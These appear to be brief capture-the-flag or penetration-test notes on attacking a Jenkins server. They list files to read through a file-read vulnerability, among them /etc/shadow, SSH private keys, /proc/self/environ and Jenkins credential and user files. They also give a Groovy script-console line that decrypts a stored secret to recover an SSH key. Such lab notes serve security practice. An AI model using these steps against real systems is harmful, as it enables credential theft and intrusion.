jenkins had file read vuln
foothold - enumerate /proc/self/environ
app was running at /var/jenkins_home

/etc/passwd
/etc/shadow
/home/*/.ssh/id_rsa
/var/www/html/config.php
/var/lib/jenkins/credentials.xml
/proc/self/environ

/proc/self/cmdline


/var/jenkins_home/users/users.xml
/var/jenkins_home/users/jennifer_12108429903186576833/config.xml

go to /script 
get hidden ssh key from 
println( hudson.util.Secret.decrypt(" {AQAAABAAAAowLrfCrZx9bassFMcYCdYHaB1OTIcTxtaaMR8IMMaKSM=}") )